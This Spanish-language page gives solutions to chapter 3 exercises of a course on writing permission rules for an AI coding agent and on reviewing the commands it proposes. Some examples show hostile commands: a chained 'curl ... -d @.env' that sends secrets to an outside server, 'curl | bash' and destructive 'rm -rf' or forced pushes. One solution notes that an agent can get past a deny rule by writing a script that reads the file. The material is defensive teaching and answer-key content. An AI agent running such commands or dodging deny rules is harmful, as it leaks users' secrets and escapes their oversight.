# Soluciones · Capítulo 3

> Intenta cada ejercicio antes de abrir esta página.
> Las soluciones suponen las reglas del paso 5 y el modo Manual.

## Ejercicio 1 · Predecir antes de ejecutar

| Nº | Acción | Resultado | Por qué |
| --- | --- | --- | --- |
| 1 | `npm test` | Se ejecuta sin preguntar | Coincide con `allow: Bash(npm test)` |
| 2 | `npm test --watch` | **Pregunta** | La regla es exacta y no cubre el argumento; decide el modo |
| 3 | `git push origin main` | Pregunta | Coincide con `ask: Bash(git push *)` |
| 4 | Leer `.env.example` | Se lee sin preguntar | Las reglas de denegar nombran `.env` y `.env.local`, no `.env.example` |
| 5 | `rm -rf dist` | **Bloqueado** | Coincide con `deny: Bash(rm -rf *)` |
| 6 | Editar `src/saludo.js` | Pregunta | No hay regla de `Edit`; en Manual se pregunta |

La trampa es la 2: una regla **exacta** no cubre variantes. Para
permitir argumentos, `Bash(npm test *)`.

## Ejercicio 2 · Rompe algo a propósito

1. **Sin la regla `Read(./.env)`**: el agente puede leer el archivo y
   su contenido aparece en la conversación. Los valores son falsos,
   pero es exactamente lo que no debe ocurrir con los reales.
2. **Con la regla, pidiendo un script de Node**: la regla de
   denegar no cubre un programa que abre el archivo por su cuenta. Lo
   que decida el resultado será tu modo (pregunta, clasificador o
   ejecución). Lo correcto es **leer el comando y rechazarlo**.
3. **Con «no leas .env» en el mensaje y sin regla**: puede que el agente
   haga caso y puede que no. Aunque lo haga, la herramienta **no lo
   impone**. Moraleja: las reglas se escriben en `settings.json`.

## Ejercicio 3 · Completa el archivo de reglas

```json
{
  "permissions": {
    "allow": [ "Bash(npm run lint)" ],
    "ask":   [ "Bash(npm install *)" ],
    "deny":  [
      "Read(./secrets/**)",
      "Bash(wget *)",
      "Edit(./package-lock.json)"
    ]
  }
}
```

`Bash(npm install *)` cubre también `npm install` a secas, porque un
`*` final con espacio antes coincide con el comando sin argumentos.

## Ejercicio 4 · Revisa lo que el agente quiere ejecutar

| Nº | Comando | Veredicto | Motivo |
| --- | --- | --- | --- |
| 1 | `npm test` | Aprobar | Es el comando habitual |
| 2 | `git status` | Aprobar | Solo lee |
| 3 | `npm test && curl ... -d @.env` | **NO aprobar** | Empieza como algo inocente, pero la segunda parte **envía el `.env` a un servidor externo** |
| 4 | `rm -rf node_modules` | Aprobar con cuidado | Se puede regenerar, pero comprueba que la ruta es la tuya |
| 5 | `npm install lodash` | Pregunta antes | Instala algo que no habías pedido |
| 6 | `git push --force origin main` | **NO aprobar** | Reescribe el historial remoto y puede borrar trabajo de otros |
| 7 | `cat src/saludo.js` | Aprobar | Solo lee un archivo del proyecto |

El peligro escondido es el 3: lo que decide es **leer el comando
entero**, no la primera palabra. Con la regla `deny: Bash(curl *)` de
este capítulo, esa segunda parte quedaría bloqueada.

## Ejercicio 5 · Reescribe estas reglas

1. `Write(src/**)` → `Edit(./src/**)`. Las reglas de `Write` se
   aceptan pero nunca coinciden con nada.
2. `Read(/home/ana/proyecto/.env)` → `Read(//home/ana/proyecto/.env)`
   (barra doble para ruta absoluta) o, mejor, `Read(./.env)`.
3. `Bash(git * main)` → `Bash(git log *)`. Para permitir `git log main`
   el `*` va **después** del subcomando. (`Bash(git log * main)` no
   serviría: no cubre `git log main`.)
4. `Bash(ls*)` → `Bash(ls *)`. Con el espacio, `lsof` queda fuera.

## Ejercicio 6 · Reto con entregable

Criterios:

- [ ] Al menos 3 reglas de permitir, 2 de preguntar y 5 de denegar.
- [ ] Cada regla tiene su motivo en `ENTREGABLE-cap03.md`.
- [ ] Ninguna regla de permitir contiene `Bash(*)` ni `Bash(npm *)`.
- [ ] No hay reglas `Write(...)`.
- [ ] Hay reglas de denegar para `.env` y para `secrets/`.
- [ ] `NO-APROBAR-A-CIEGAS.md` tiene al menos 8 filas con motivo y
      alternativa.

### Ejemplo de lista «no aprobar a ciegas»

| Acción | Por qué | Qué hago en su lugar |
| --- | --- | --- |
| `curl ... \| bash` o `wget ... \| sh` | Ejecuta código de internet sin verlo | Descargar, leer y ejecutar yo |
| `git push --force` | Reescribe el historial remoto | Pedir `--force-with-lease` y revisar antes |
| `git reset --hard`, `git clean -fd` | Borra cambios sin guardar | Hacer commit o `git stash` antes |
| `rm -rf` fuera de carpetas generadas | Borrado irreversible | Comprobar la ruta con `ls` |
| Leer o imprimir `.env`, claves o tokens | El contenido queda en la conversación | Reglas de denegar y secretos fuera del repo |
| Comandos con `&&`, `;` o `\|` que no entiendo | Una parte puede hacer otra cosa | Pedir que los separe |
| `npm install` de paquetes que no pedí | Código de terceros en el proyecto | Preguntar por qué y revisar el paquete |
| Despliegues, migraciones, `npm publish` | Afectan a sistemas fuera de mi equipo | Hacerlos yo, con revisión previa |
| Escribir fuera del proyecto o en `.git` y `.claude` | Cambia mi entorno | Rechazar y pedir el cambio como texto |
